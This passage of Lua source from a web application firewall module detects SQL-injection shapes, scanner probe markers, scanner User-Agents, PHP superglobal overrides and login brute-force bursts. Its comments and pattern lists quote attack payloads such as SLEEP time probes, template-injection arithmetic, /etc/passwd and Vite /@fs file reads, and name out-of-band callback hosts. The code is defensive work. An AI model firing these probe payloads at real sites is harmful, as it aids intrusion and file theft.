-- otherwise cost (count x length). sqlmap sends one or two.
local UNION_SHAPE_MAX = 16
local function union_operand(scw)
  local i, seen = 1, 0
  while seen < UNION_SHAPE_MAX do
    seen = seen + 1
    local _, e = scw:find("union", i, true)
    if not e then return false end
    local p = e + 1
    p = scw:match("^ ?all()", p) or scw:match("^ ?distinct()", p) or p
    local q = scw:match("^ ?%(? ?select ?()", p)
    if q and sql_operand_closes(scw, q) then return true end
    i = e + 1
  end
  return false
end

-- `and|or (N=N` closed like SQL: by a quote, paren, `&`, `#`, `-`, the end,
-- or a keyword glued on (`=908581170and extractvalue(`). A space and then a
-- word is prose ("and 100=100 percent").
local NUM_TAUT_KW = { "and", "or" }
local function num_tautology(scw)
  for _, kw in ipairs(NUM_TAUT_KW) do
    local i = 1
    while true do
      local _, e = scw:find("%f[%w]" .. kw .. " ?%(? ?(%d%d%d+) ?= ?%1%f[%D]", i)
      if not e then break end
      local c = scw:sub(e + 1, e + 1)
      if c == "" or c:match("^[%a%)'\"&#%-]$") then return true end
      if c == " " then
        local c2 = scw:sub(e + 2, e + 2)
        if c2 == "" or c2:match("^[%)'\"&#%-]$") then return true end
      end
      i = e + 1
    end
  end
  return false
end

-- `and|or|select [(] sleep (N)`: a time probe with a space before the
-- paren, which 309's `sleep(` tokens never see (`test' AND SLEEP (3) -- `,
-- `(SELECT SLEEP (3))x`). scw collapses runs of spaces to one.
local SLEEP_KW = { "and", "or", "select" }
local function sleep_spaced(scw)
  for _, kw in ipairs(SLEEP_KW) do
    if scw:find("%f[%w]" .. kw .. " ?%(? ?sleep %( ?%d+ ?%)") then return true end
  end
  return false
end

function _M.detect_sqli_shape(raw, scw)
  raw, scw = raw or "", scw or ""
  if has(scw, "union") and union_operand(scw) then return "UNION_OPERAND" end
  if (has(raw, "chr(") or has(raw, "char("))
     and (raw:find("%f[%w]cha?r%(%d%d?%d?%)[ +]*||[ +]*cha?r%(%d")
          or raw:find("%f[%w]cha?r%(%d%d?%d?%)[ +]*||[ +]*%([ +]*cha?r%(%d")
          or raw:find("%f[%w]cha?r%(%d%d?%d?%)[ ]*%+[ +]*cha?r%(%d")
          or raw:find("%f[%w]cha?r%(%d%d?%d?%)[ ]*%+[ +]*%([ ]*cha?r%(%d")) then
    return "CHR_CONCAT"
  end
  if has(raw, "/*") and raw:find("/%*m?!%d*%a") then return "EXEC_COMMENT" end
  if has(scw, "=") and num_tautology(scw) then return "NUM_TAUTOLOGY" end
  if has(raw, "order") and raw:find("order[ +]+by[ +]+%d+[ +]*%-%-[ +]*%-") then
    return "ORDER_BY_DASH"
  end
  if has(scw, "sleep (") and sleep_spaced(scw) then return "SLEEP_SPACE" end
  return nil
end
end

do -- own scope: the main chunk is at LuaJIT's 200-local limit
-- detect_probe_marker (rule 335: VITE_FS and LFI_ABS challenge_v2, OAST and
-- SSTI_ARITH logonly): the markers a scanner leaves in a request to see
-- whether a hole answers, measured on the fleet's access logs (2026-12-21,
-- 8 nodes, every kept rotation): none of them matched a legitimate request,
-- and before this rule nothing caught them.
-- docs/waf.md "Probe markers (335) and scanner User-Agents (336)".
--   OAST        an out-of-band canary host (Acunetix bxss.me, interactsh,
--               Burp Collaborator, …) anywhere in the path or query: the
--               scanner waits for that host's DNS / HTTP callback. A host
--               whose label runs into the suffix ("notbxss.me") is not one.
--   SSTI_ARITH  a template / shell expression multiplying two numbers:
--               `{{27084*27084}}`, `${7*7}`, `#{7*7}`, `<%= 7*7 %>`,
--               `$((6*7))`, `{{7*'7'}}`. The scanner reads the product back.
--               A template tag that does not multiply two numbers
--               (`{{site_source_name}}`, a Facebook ad macro) is not one.
--   VITE_FS     a Vite dev-server path: `/@fs/…` (anywhere in the path:
--               `/app/@fs/proc/self/environ`), `/@fsC:/…`, `/@id/__vite…`
--               (CVE-2025-30208 / -31125 / -32395 probes). No site here
--               runs a Vite dev server behind the edge.
--   LFI_ABS     a query value that IS a sensitive absolute file:
--               `/etc/passwd`, `/etc/shadow`, `/proc/self/environ|cmdline`,
--               `c:\windows\win.ini` (optionally `file://`). 103 / 304 need
--               a `../`; `?file=C:\Windows\win.ini` and `?template=/etc/passwd`
--               carry none.
-- path = the request path (decoded); scan = the path + query scan string
-- (decoded twice, lowercased, '+' kept); args_n = the query alone, normalized
-- the same way.
local OAST_HOSTS = {
  "bxss.me", "oast.pro", "oast.live", "oast.site", "oast.online", "oast.fun",
  "oast.me", "interact.sh", "interactsh.com", "burpcollaborator.net",
  "oastify.com", "dnslog.cn", "ceye.io", "requestrepo.com", "pingb.in",
  "xss.ht",
}
-- At most OAST_SCAN_MAX occurrences of one suffix are looked at, so a query
-- of thousands of "xbxss.me" costs a bounded number of finds.
local OAST_SCAN_MAX = 16
local function oast_host(s)
  for _, h in ipairs(OAST_HOSTS) do
    local i, seen = 1, 0
    while seen < OAST_SCAN_MAX do
      seen = seen + 1
      local b, e = s:find(h, i, true)
      if not b then break end
      local before = b > 1 and s:sub(b - 1, b - 1) or ""
      local after = s:sub(e + 1, e + 1)
      if not before:match("^[%w_%-]$") and not after:match("^[%w_%-]$") then
        return true
      end
      i = e + 1
    end
  end
  return false
end

local N = "%d[%d.]*"
local SP = "[ +]*"
local SSTI_PATS = {
  "{{" .. SP .. N .. SP .. "%*" .. SP .. "['\"]?" .. N .. "['\"]?" .. SP .. "}}",
  "[$#]{" .. SP .. N .. SP .. "%*" .. SP .. N .. SP .. "}",
  "<%%=" .. SP .. N .. SP .. "%*" .. SP .. N .. SP .. "%%>",
  "%$%(%(" .. SP .. N .. SP .. "%*" .. SP .. N .. SP .. "%)%)",
}
local function ssti_arith(s)
  if not has(s, "*") then return false end
  for _, p in ipairs(SSTI_PATS) do
    if s:find(p) then return true end
  end
  return false
end

local LFI_FILES = {
  "/etc/passwd", "/etc/shadow", "/proc/self/environ", "/proc/self/cmdline",
}
-- The byte before the file: the start of the query or a value separator.
local function lfi_boundary(s, b)
  if b == 1 then return true end
  local c = s:sub(b - 1, b - 1)
  if c == "=" or c == "&" or c == "," or c == ";" or c == " " or c == "+" then return true end
  -- `file:///etc/passwd`: a short window, so a query of thousands of
  -- `//etc/passwd` copies no more than 16 bytes per occurrence.
  if c == "/" then return s:sub(b > 16 and b - 16 or 1, b - 1):find("file:/+$") ~= nil end
  return false
end
local function lfi_abs(a)
  for _, f in ipairs(LFI_FILES) do
    local i = 1
    while true do
      local b, e = a:find(f, i, true)
      if not b then break end
      local after = a:sub(e + 1, e + 1)
      if lfi_boundary(a, b) and (f:sub(1, 6) == "/proc/" or not after:match("^[%w_%-]$")) then
        return true
      end
      i = e + 1
    end
  end
  if has(a, "win.ini") then
    local b = a:find("[\\/]+windows[\\/]+win%.ini")
    if b then
      local c = (b > 2 and a:sub(b - 2, b - 1) == "c:") and b - 2 or b
      if lfi_boundary(a, c) then return true end
    end
  end
  return false
end

function _M.detect_probe_marker(path, scan, args_n)
  path, scan, args_n = lower(path or ""), scan or "", args_n or ""
  if has(path, "/@") and (has(path, "/@fs/") or path:find("/@fs%a:")
                          or path:sub(1, 11) == "/@id/__vite") then
    return "VITE_FS"
  end
  -- Before OAST / SSTI_ARITH, which the caller never enforces: one of those
  -- next to the file read would take its challenge away.
  if args_n ~= "" and lfi_abs(args_n) then return "LFI_ABS" end
  if oast_host(scan) then return "OAST" end
  if ssti_arith(scan) then return "SSTI_ARITH" end
  return nil
end

-- detect_scanner_ua (rule 336, challenge_v2): User-Agents that name a scanner or
-- misspell a browser on purpose, measured on the same logs. None loaded a
-- page's assets like a browser.
--   UA_MOZLILA          `Mozlila/5.0 (… Bulid/NRD90M …) … Moblie Safari`:
--                       the webshell hunt for `/images/images/cache.php`,
--                       `/moddofuns.php`, `/filefuns.php`. The token is the
--                       misspelt product, not `Bulid/`: some real Huawei
--                       browsers send `Bulid/` and load pages like people.
--   UA_NEMESIIS         `nemesiis-bulk/3.0 (CVE-…)`, `bissa-nemesiis/1.0`,
--                       `nemesiis-go/1.0`: ASP.NET `/(X(A))/` and `a"b.aspx`
--                       probes.
--   UA_PHPREGEXSCANNER  `PhpRegexScanner/1.0`: SQLi and SSTI probes in
--                       shop filters.
local SCANNER_UA = {
  { "mozlila/",        "UA_MOZLILA" },
  { "nemesiis",        "UA_NEMESIIS" },
  { "phpregexscanner", "UA_PHPREGEXSCANNER" },
}
function _M.detect_scanner_ua(headers)
  headers = headers or {}
  local ual = lower(header_string(headers["user-agent"] or headers["User-Agent"]))
  if ual == "" then return nil end
  for _, t in ipairs(SCANNER_UA) do
    if has(ual, t[1]) then return t[2] end
  end
  return nil
end
end

-- detect_cf_noclient (rule 337, logonly): a request from Cloudflare that
-- names no real client. A site proxied by Cloudflare sends CF-Connecting-IP
-- with the visitor's address; a Cloudflare Worker's own subrequest (anyone's
-- Worker, fetching any host) sends none, or the Workers placeholder
-- 2a06:98c0:3600::103. Fleet read 2026-12-15..21 (8 nodes): ~94k such
-- requests with no header and ~14.6k with the placeholder, from up to ~6.3k
-- Cloudflare addresses per node, ~65% `/.git/HEAD` / `/.git/config`, ~4.2k
-- `/wp-admin/install.php?step=1`; mixed with real services hosted on
-- Workers (feed readers, monitors, mail image proxies). Nothing can ban the
-- source (a Cloudflare address), hence measured first.
--   ip, peer, cf_ip   the client (after realip), the TCP peer, the raw
--                     CF-Connecting-IP header;
--   is_trusted        cfm_selfip.is_trusted_proxy (injected for tests):
--                     true / false / nil (unknown: no hit).
-- Tags: NOCLIENT (Cloudflare peer, no header), WORKER (the placeholder),
-- CF_CLIENT (the header names another Cloudflare address); ":CFW" appended
-- when the request carries a CF-Worker header (its value is never in the
-- tag).
do
  local CF_WORKER_PLACEHOLDER = "2a06:98c0:3600::103"
  function _M.detect_cf_noclient(ip, peer, cf_ip, headers, is_trusted)
    if type(is_trusted) ~= "function" then return nil end
    ip, peer, cf_ip = ip or "", peer or "", cf_ip or ""
    if peer == "" or ip == "" then return nil end
    local tag
    if ip == peer then
      -- realip named no client: no header, or one it would not take. A
      -- Cloudflare peer is then a request nobody is behind; anything else is
      -- a direct client (its own CF-* headers are ignored).
      if is_trusted(peer) ~= true then return nil end
      tag = "NOCLIENT"
    else
      -- realip took the client from the header, so the peer is trusted.
      local lip = lower(ip)
      if lip == CF_WORKER_PLACEHOLDER then
        tag = "WORKER"
      elseif is_trusted(lip) == true then
        tag = "CF_CLIENT"
      else
        return nil
      end
    end
    headers = headers or {}
    if header_string(headers["cf-worker"] or headers["CF-Worker"]) ~= "" then
      tag = tag .. ":CFW"
    end
    return tag
  end
end

-- Superglobal / variable-override probe. A request parameter whose KEY is a
-- PHP superglobal / reserved name (e.g. `?_SERVER[x]=`, `&GLOBALS[x]=`, or
-- `_GET[x]=` in the body) is a PHP variable-poisoning attempt against code
-- using extract() / import_request_variables() / register_globals-style
-- patterns — the value gets injected as the named PHP variable.
--
-- Anchored to a parameter boundary so it matches the param NAME, not the
-- value: each pattern requires a `?`/`&`/`;` delimiter immediately before the
-- name and a `=` or `[` immediately after. Ordinary fields whose name merely
-- ENDS in one of these (`db_server=`, `mail_server=`, `name_server=`) are
-- preceded by a non-delimiter byte and do NOT match; a superglobal appearing
-- as a value (`?x=_server`) is preceded by `=` and does NOT match either.
-- An edge proxy can only flag this (it can't unset the key the way an
-- in-process PHP WAF does), so this ships at `logonly` (rule 318).
local SUPERGLOBAL_PATTERNS = {}
do
  local names = {
    "_get", "_post", "_request", "_cookie", "_server",
    "_env", "_files", "_session", "globals",
  }
  for i = 1, #names do
    SUPERGLOBAL_PATTERNS[i] = { name = names[i], pat = "[?&;]" .. names[i] .. "[=%[]" }
  end
end

function _M.detect_superglobal_override(uri, args, _s)
  -- Prefix a delimiter so a name at the very start of the scan string is
  -- still preceded by a boundary; normalize() has already lowercased and
  -- url-decoded, so an uppercase `_SERVER` / encoded `%5B` is covered.
  local s = "&" .. (_s or scan_str(uri, args))
  for i = 1, #SUPERGLOBAL_PATTERNS do
    if string.find(s, SUPERGLOBAL_PATTERNS[i].pat) then
      return SUPERGLOBAL_PATTERNS[i].name
    end
  end
  return nil
end

-- ─────────────────────────────────────────────────────────────────────────────
-- AUTH / BRUTE / XML-RPC HELPERS
-- ─────────────────────────────────────────────────────────────────────────────

-- log-cfm.lua's auth_field skips any POST whose URI holds neither "login"
-- nor "admin" before calling this: a new leg keyed on neither must change
-- that pre-check too (scripts/tests/cfm_log_auth_test.lua pins every leg).
local function auth_endpoint_tag(uri, method)
  uri = lower(uri or "")
  method = lower(method or "get")

  if has(uri, "/wp-login.php") then return "AUTH_WP_LOGIN" end
  -- phpMyAdmin's index.php serves every action, so not login-only: a POST
  -- there counts only with a password field (pma_password on its login
  -- form; none of its other forms posts one).
  if has(uri, "phpmyadmin") and method == "post" then return "AUTH_PHPMYADMIN" end
  if has(uri, "/xmlrpc.php")   then return "AUTH_WP_XMLRPC" end
  if has(uri, "/user/login") then return "AUTH_DRUPAL_LOGIN" end


if has(uri, "/administrator/index.php") then
  -- Treat Joomla admin as auth only for real login-ish flows,
  -- not every authenticated backend/template/ajax request.
  if method == "post" then
    return "AUTH_JOOMLA_ADMIN"
  end

  if has(uri, "option=com_login") then
    return "AUTH_JOOMLA_ADMIN"
  end

  if has(uri, "view=login") then
    return "AUTH_JOOMLA_ADMIN"
  end
end



  if has(uri, "/admin") and (has(uri, "login") or has(uri, "auth")) then
    return "AUTH_MAGENTO_ADMIN"
  end
  if has(uri, "/admin/") and (has(uri, "index.php") or has(uri, "login")) then
    return "AUTH_OPENCART_ADMIN"
  end

  if has(uri, "/admin/login") then return "AUTH_ADMIN_LOGIN" end
  if has(uri, "/login") and method == "post" then return "AUTH_LOGIN_POST" end

  return nil
end
_M.auth_endpoint_tag = auth_endpoint_tag

-- client_key: the per-client counter key for ip (cfm_selfip.count_key: an
-- IPv6 client's /64, docs/edge-ipv6.md "IPv6 /64 grouping"); the address
-- itself when cfm_selfip cannot load (the client key then, cfm_ipkey).
function _M.client_key(ip) -- not a local: the chunk is at LuaJIT's 200-local cap
  local ok, sip = pcall(require, "cfm_selfip")
  if ok and type(sip) == "table" and sip.count_key then return sip.count_key(ip) end
  local ok2, ik = pcall(require, "cfm_ipkey")
  if ok2 and type(ik) == "table" and ik.client then return ik.client(ip) end
  return ip
end


-- A fixed-window hit counter: the count of hits on key in the window its
-- first hit opened (`win` seconds). cfm_shdict.incr: one atomic incr, the
-- key's TTL set at creation and left alone, so the window closes `win` after
-- its first hit as it did with the old ts/cnt pair; never dict:incr with an
-- init (cfm_shdict.lua). nil when the dict refuses (full, wrong type).
local function window_count(shdict, key, win)
  -- A window under 1 s would be no expiry (0) or a refused add (< 0).
  if not win or win < 1 then win = 1 end
  local cnt = shd.incr(shdict, key, 1, win)
  -- The first hit only opens the window, as the old ts/cnt pair did: a
  -- threshold of 1 still needs a second hit.
  if cnt and cnt < 2 then return 0 end
  return cnt
end

-- The password field names a login form posts, as PHP registers them
-- (php_var_name): WordPress `pwd`, Drupal `pass`, Joomla `passwd`, OpenCart
-- and most custom forms `password`, phpMyAdmin `pma_password`; plus `login`, Magento's login[username] +
-- login[password] array, read only on its admin route.
-- waf_body_max_len as cfm.lua reads it (cfm_cfg.lua), like XMLRPC_HIDDEN_LEN.
local AUTH_BODY_CUT = tonumber(os.getenv("CFM_WAF_BODY_MAX_LEN") or "") or 32768
_M.BODY_CUT = AUTH_BODY_CUT

-- body_was_cut: did the edge see less than the whole body PHP will read? It
-- reads the first waf_body_max_len bytes, or none of it (no Content-Length on
-- HTTP/3, a read that failed). A complete body of exactly that size reads as
-- cut too, on the safe side. The one test for "cut" (501's padded login, 511's
-- real-pingback check); keep it here rather than a copy per rule.
local function body_was_cut(body, headers)
  local clen_raw = headers and (headers["content-length"] or headers["Content-Length"])
  local clen = tonumber(header_string(clen_raw)) or 0
  return #body >= AUTH_BODY_CUT or clen > #body or (body == "" and clen_raw == nil)
end
local AUTH_QUERY_FIELDS = { route = true, _format = true }
local AUTH_PASSWORD_FIELDS = { pwd = true, pass = true, passwd = true, password = true, login = true,
                               pma_password = true }

-- Rule 501 counts credential SUBMISSIONS: a POST to a login endpoint that
-- carries a password field, read the way PHP reads the body
-- (php_request_fields). It used to count every request to the endpoint, so
-- an OpenCart / Joomla / Magento admin navigating or saving (`/admin/
-- index.php?route=…`, `POST /administrator/index.php`) or a GET of the login
-- page counted like a guess (edge Lua sweep 2026-10-09). XML-RPC carries no
-- form field and is left to 510-512, which read its payload.
--
-- Returns the tag from the threshold on (else nil), then for every submission that
-- counts the tag it counts as, and how many there were (window_count).
function _M.detect_auth_burst(ip, host, uri, method, shdict, args, body, headers)
  if not shdict or not ip or ip == "" then return nil end
  -- POST only: PHP fills $_POST for a POST alone.
  if lower(method or "") ~= "post" then return nil end
  body = body or ""
  headers = headers or {}

  local luri = lower(uri or "")
  local tag = auth_endpoint_tag(uri, method)
  -- Magento's admin login posts to the admin route itself (`/admin/`,
  -- `/admin/admin/index/index/key/…`), which no path test can tell from an
  -- admin save; its form is login[username] + login[password]. A path
  -- SEGMENT `admin` only: WordPress's /wp-admin/admin-ajax.php (its hottest
  -- POST) must not pay a field parse here.
  local magento = not tag and (luri:find("/admin/", 1, true) or luri:find("/admin$"))
  if not tag and not magento then return nil end
  -- XML-RPC is 510-512's (they read its payload, Jetpack carve-out included).
  if tag == "AUTH_WP_XMLRPC" then return nil end

  -- An endpoint that only logs in. The Joomla / OpenCart admin index serves
  -- every admin action, so only its login route qualifies (OpenCart's sits in
  -- the query; Joomla's option=com_login is posted in the body).
  -- The query keys as PHP registers them in $_GET (php_request_fields):
  -- `route=common%2Flogin`, `%5Fformat=`, `.format=` (PHP's `_format`).
  -- Parsed only for the two tags that read it. The value is compared after
  -- its leading blanks, as OpenCart 4 trims $_GET (`route=%20common/login`).
  local q
  local function q_has(name, prefix)
    if not q then
      q = (args and args ~= "") and _M.php_request_fields("get", args, "", headers, AUTH_QUERY_FIELDS) or {}
    end
    for _, v in ipairs(q[name] or {}) do
      if not prefix or lower((v:gsub("^[%s%z]+", ""))):sub(1, #prefix) == prefix then return true end
    end
    return false
  end
  local login_only = tag == "AUTH_WP_LOGIN" or tag == "AUTH_DRUPAL_LOGIN" or tag == "AUTH_LOGIN_POST"
    or tag == "AUTH_ADMIN_LOGIN" or tag == "AUTH_MAGENTO_ADMIN"
    or (tag == "AUTH_OPENCART_ADMIN" and q_has("route", "common/login"))

  -- The edge reads the first waf_body_max_len bytes of a body, or none of it
  -- (no Content-Length on HTTP/3, a read that failed). A login form is never
  -- that big: a body cut there (a complete one of exactly that size reads as
  -- cut too, on the safe side), or a POST whose body went unread, was padded
  -- to push the password past the cut, and PHP still reads it. Counted by the
  -- path, as the rule always did, on a login-only endpoint; a big body on an
  -- admin index is an upload or a save. Residual: a Joomla admin login padded
  -- past the cut (its login posts a session CSRF token too).
  local cut = body_was_cut(body, headers)
  if body == "" and not cut then return nil end

  local cred = false
  if cut then
    cred = login_only
  elseif tag == "AUTH_DRUPAL_LOGIN" and q_has("_format") then
    -- Drupal's REST login decodes the body by `_format` (json, xml …),
    -- whatever the Content-Type says: any body is a login attempt.
    cred = true
  else
    local f = _M.php_request_fields("post", args, body, headers, AUTH_PASSWORD_FIELDS)
    local function in_body(t)
      local n = 0
      for i = 1, #(t or {}) do if t.srcs[i] == "body" then n = n + 1 end end
      return n
    end
    if magento then
      if in_body(f.login) >= 2 then tag, cred = "AUTH_MAGENTO_ADMIN", true end
    else
      -- `login` alone is a username; two of them are Magento's
      -- login[username] + login[password] (its storefront loginPost too).
      for name, t in pairs(f) do
        if name ~= "login" and in_body(t) > 0 then cred = true; break end
      end
      if not cred and in_body(f.login) >= 2 then cred = true end
      -- A JSON login (SPA forms): a password key in the body, by media type
      -- or by shape, its \u00XX escapes decoded as json_decode reads them.
      if not cred and (php_media_type(php_content_type(headers)):find("json", 1, true) or body:find("^%s*{")) then
        local lb = lower(util.json_unescape_ascii(body))
        cred = lb:find('"pass"%s*:') or lb:find('"password"%s*:') or lb:find('"pwd"%s*:')
               or lb:find('"passwd"%s*:') or false
      end
    end
  end
  if not cred then return nil end

  local win = tonumber(CFG.auth_window_sec or 20) or 20
  local thr = tonumber(CFG.auth_burst_threshold or 8) or 8

  -- Per client across vhosts, whatever `host` says (cfm_waf.lua step 25).
  local host_key = "-"

  -- One atomic counter per window (window_count): the get-then-set pair it
  -- replaces lost increments between workers and could restart a window.
  -- Per client: an IPv6 client's /64 (client_key).
  local cnt = window_count(shdict, "auth|w|" .. _M.client_key(ip) .. "|" .. host_key .. "|" .. tag, win)
  return cnt and cnt >= thr and tag or nil, tag, cnt
end

-- Returns the tag of a hit (else nil); then what the request is by itself, `:COUNTS` for a
-- HEAD that is a hit from the threshold on only; then how many of those there were.
function _M.detect_wp_login_probe(uri, method, headers, ip, host, shdict)
  uri = lower(uri or "")
  method = lower(method or "get")
  headers = headers or {}

  if not has(uri, "/wp-login.php") then return nil end

  local ua  = lower(headers["user-agent"] or headers["User-Agent"] or "")
  local ref = lower(headers["referer"]   or headers["Referer"]   or "")
  local accept = lower(headers["accept"] or headers["Accept"] or "")

  if method == "head" then
    local empty_ua = (ua == "")
    local missing_accept = (accept == "")
    local suspicious_ua_family =
      has(ua, "sqlmap") or has(ua, "nikto") or has(ua, "nmap") or has(ua, "masscan")
      or has(ua, "curl/") or has(ua, "python-requests") or has(ua, "wget/")

    local repeated_head, counted = false, nil
    if shdict and ip and ip ~= "" then
      local win = tonumber(CFG.auth_wp_login_head_window_sec or 20) or 20
      local thr = tonumber(CFG.auth_wp_login_head_threshold or 3) or 3
      -- Per client across vhosts, whatever `host` says (cfm_waf.lua step 25).
      local host_key = "-"

      -- Per client: an IPv6 client's /64 (client_key).
      local cnt = window_count(shdict, "authwph|w|" .. _M.client_key(ip) .. "|" .. host_key .. "|AUTH_WP_LOGIN_HEAD", win)
      if cnt and cnt >= thr then
        repeated_head = true
      end
      counted = cnt
    end

    local certain = empty_ua or missing_accept or suspicious_ua_family
    return (certain or repeated_head) and "AUTH_WP_LOGIN_HEAD" or nil,
      certain and "AUTH_WP_LOGIN_HEAD" or "AUTH_WP_LOGIN_HEAD:COUNTS", counted
  end

  if method == "post" and ua == "" and ref == "" then
    return "AUTH_WP_LOGIN_NO_UA_REF", "AUTH_WP_LOGIN_NO_UA_REF"
  end

  return nil
end

-- The networks WordPress.com / Jetpack call a site's xmlrpc.php from, as
-- Jetpack publishes them (https://jetpack.com/ips-v4.txt, the same eight
-- ranges as its "Add Jetpack IPs to an Allowlist" page; read 2026-10-09).
-- CFG.xmlrpc_jetpack_nets overrides the list (cfm_waf_config.lua) when they
-- change. IPv4 only: Jetpack publishes no IPv6 range.
local JETPACK_NETS_DEFAULT = {
  "122.248.245.244/32", "54.217.201.243/32", "54.232.116.4/32", "192.0.80.0/20",
  "192.0.96.0/20", "192.0.112.0/20", "195.234.108.0/22", "192.0.64.0/18",
}
local jp_src, jp_ranges
local function ipv4_num(ip)
  local a, b, c, d = ip:match("^(%d+)%.(%d+)%.(%d+)%.(%d+)$")
  if not a then return nil end
  a, b, c, d = tonumber(a), tonumber(b), tonumber(c), tonumber(d)
  if a > 255 or b > 255 or c > 255 or d > 255 then return nil end
  return ((a * 256 + b) * 256 + c) * 256 + d
end
local function jetpack_ranges()
  local src = CFG.xmlrpc_jetpack_nets
  if type(src) ~= "table" then src = JETPACK_NETS_DEFAULT end
  if src ~= jp_src then
    local r = {}
    for _, cidr in ipairs(src) do
      local ip, bits = tostring(cidr):match("^([%d%.]+)/(%d+)$")
      local n, b = ip and ipv4_num(ip), tonumber(bits)
      if n and b and b >= 0 and b <= 32 then
        local size = 2 ^ (32 - b)
        local lo = n - (n % size)
        r[#r + 1] = { lo, lo + size - 1 }
      end
    end
    jp_src, jp_ranges = src, r
  end
  return jp_ranges
end
local function is_jetpack_ip(ip)
  ip = tostring(ip or ""):gsub("^::ffff:", "")
  local n = ipv4_num(ip)
  if not n then return false end
  for _, r in ipairs(jetpack_ranges()) do
    if n >= r[1] and n <= r[2] then return true end
  end
  return false
end
_M.is_jetpack_ip = is_jetpack_ip

-- Narrow carve-out for known-legit WordPress XML-RPC traffic.
-- Goal: avoid challenging Jetpack while keeping generic XML-RPC protection.
-- The markers below are the client's to send (`?for=jetpack`, a UA, the word
-- in the body), so since 2026-10-09 the request must also come from a
-- Jetpack network (is_jetpack_ip): a marker alone let any client run
-- system.multicall / pingback.ping past rules 510-512 and 501.
local function is_known_legit_xmlrpc(uri, args, headers, body, ip)
  uri = lower(uri or "")

  -- F24: gate on the URI FIRST. This predicate runs on the WAF hot path for every
  -- request (cfm_waf.lua sections 26 & 28), but only /xmlrpc.php traffic can ever
  -- be "legit xmlrpc" — so short-circuit before the args/body normalize
  -- (double-url-decode + lowercase + cap) below, which was pure waste on the
  -- ~99% of requests that aren't xmlrpc.
  if not has(uri, "/xmlrpc.php") then
    return false
  end
  if not is_jetpack_ip(ip) then
    return false
  end

  args = normalize(cap(args or "", CFG.max_scan_len))
  body = normalize(cap(body or "", CFG.max_scan_len))
  headers = headers or {}

  local ua = lower(headers["user-agent"] or headers["User-Agent"] or "")

  -- Jetpack commonly identifies itself via query/body markers.
  if has(args, "for=jetpack") then
    return true
  end
  if has(body, "jetpack") then
    return true
  end
  if has(ua, "jetpack") or has(ua, "wordpress.com") then
    return true
  end

  return false
end
_M.is_known_legit_xmlrpc = is_known_legit_xmlrpc

-- API-style endpoints should not be judged by browser-only heuristics
-- like Referer/Accept quality. Keep UA quality scoring, but suppress
-- browser-behavior penalties on narrow machine endpoints only.
local function is_machine_style_endpoint(uri)
  local u = lower(uri or "")
  if u == "" then return false end

  -- Magento token endpoints
  if has(u, "/rest/v1/integration/admin/token") then return true end
  if has(u, "/rest/v1/integration/customer/token") then return true end

  -- WooCommerce / WP API
  if has(u, "/wp-json/wc/") then return true end
  if has(u, "/wp-json/wc-") then return true end
  if has(u, "/wp-json/wc_") then return true end

  -- Known app-to-app/payment style routes seen in logs
  if has(u, "/shop-api/") then return true end
  if has(u, "/transaction-payment-created") then return true end
  if has(u, "/payments_methods_endpoint") then return true end

  -- Generic machine endpoints. `webhook` matches anywhere in the path, not only
  -- as a leading segment: gateway plugins name the receiver after themselves
  -- (`/includes/payments/viva/viva_webhook.php`, `stripe-webhook.php`), and the
  -- old `/webhook` prefix left Viva Wallet's webhooks challenged — which a
  -- server-to-server POST can never solve (FP 2026-09-22, rule 201).
  if has(u, "webhook")     then return true end
  if has(u, "/callback")   then return true end
  if has(u, "/oauth")      then return true end
  if has(u, "/auth/token") then return true end
  if has(u, "/api")    then return true end

  if has(u, "/auth/realms/") 			then return true end
  if has(u, "/realms/") 			then return true end
  if has(u, "/protocol/openid-connect/") 	then return true end
  if has(u, "/.well-known/openid-configuration") then return true end
  if has(u, "/.well-known/jwks.json")		then return true end
  if has(u, "/sso/") 				then return true end
  if has(u, "/paypal/ipn") 			then return true end
  if has(u, "/adyen/") 				then return true end
  if has(u, "/payment/callback")		then return true end
  if has(u, "/bitbucket-hook") 			then return true end
  if has(u, "/rest/") 				then return true end
  if has(u, "/graphql") 			then return true end
  if has(u, "/wp-json/") 			then return true end
  if has(u, "/wc-api/") 			then return true end
  -- (The query form `?wc-api=` is is_front_controller_machine_query's: this helper only sees
  -- the path.)
  if has(u, "/mobile-api/")			then return true end
  if has(u, "/client-api/")			then return true end
  if has(u, "/public-api/")			then return true end
  if has(u, "/upload")				then return true end
  if has(u, "/queue")				then return true end
  if has(u, "/jobs")				then return true end

  return false
end

-- WooCommerce's legacy API route: gateways build their server-to-server
-- callback URL from home_url() as `?wc-api=<Gateway>` — `/?wc-api=…`, a
-- subdirectory home `/shop/?wc-api=…`, or `/index.php?wc-api=…` (Viva Wallet,
-- PayPal Standard, …); the pretty form `/wc-api/<Gateway>/` is a path and sits
-- in the list above. The key is a QUERY arg, which is_machine_style_endpoint
-- can't see (it gets the decoded path only), so the `/?wc-api=` entry that used
-- to sit there never matched anything and every such webhook was scored like a
-- browser (FP 2026-09-22: Viva's no-UA webhooks challenged on rule 201).
-- Scoped to the paths WordPress routes it from, so `?wc-api=1` appended to an
-- arbitrary probe path does not relax that path's scoring.
--
-- The same holds for WordPress's REST API reached through the front
-- controller: `?rest_route=` is the plain-permalink form of `/wp-json/`
-- (listed above), and gateways build their callback from rest_url(), so on a
-- site without pretty permalinks it arrives as `/index.php?rest_route=/<ns>/…`
-- (FP 2026-11-12..30, earth: Viva's WooCommerce plugin,
-- `?rest_route=/wc_vivacom_smart/v1/payments_methods_endpoint`, ~120 no-UA
-- JSON webhooks challenged on rule 201). Same scoping, and the value must be
-- a route: WordPress routes start with `/` (raw or `%2F`), so `rest_route=1`
-- appended to another app's /index.php (Joomla, OpenCart, …) relaxes nothing.
-- (One function for both keys: the module is at LuaJIT's 200-local limit.)
local function is_front_controller_machine_query(ul, args)
  if not (ul == "" or ul:sub(-1) == "/" or ul:sub(-10) == "/index.php") then return false end
  local a = "&" .. lower(args or "")
  local v = a:match("&wc%-api=([^&]*)")
  if v ~= nil and v ~= "" then return true end
  v = a:match("&rest_route=([^&]*)")
  return v ~= nil and (v:sub(1, 1) == "/" or v:sub(1, 3) == "%2f")
end


-- The method names an XML-RPC body calls, as WordPress's IXR_Message reads
-- them. IXR collects character data into one buffer that every start tag and
-- every end tag clears; comments and processing instructions do not touch it;
-- CDATA sections and character / predefined entity references add their
-- text; at </methodName> the method is trim(buffer) (the last one is the
-- call). This reader replays exactly those events over the body, in one
-- linear pass (plain finds only: a pattern with `.-` over attacker text was
-- seconds of CPU per 32 KB request), and returns every name. So
-- `system&#46;multicall`, `<![CDATA[system.multicall]]>`,
-- `system<!---->.multicall`, `junk<x/>system.multicall` (the text after the
